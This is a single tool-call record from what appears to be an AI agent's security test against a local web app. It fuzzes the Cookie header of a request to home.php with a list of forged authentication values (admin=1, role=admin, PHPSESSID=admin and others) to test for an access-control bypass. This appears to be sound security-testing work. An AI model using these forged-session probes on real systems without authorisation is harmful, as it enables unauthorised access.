# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"探测 home.php 的访问控制实现, 测试伪造 Cookie/会话值是否绕过","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"max-body-size":900,"max-requests":12,"packet":"GET /home.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nCookie: {{params(c)}}\r\nUser-Agent: probe\r\nConnection: close\r\n\r\n","redirect-times":0,"timeout":10,"variables":{"c":["admin=1","logged_in=1","loggedin=1","authenticated=1","user=admin","username=admin","role=admin","is_admin=1","PHPSESSID=admin","auth=1","session=1","admin=true"]}},"identifier":"probe_home_cookie"}
```

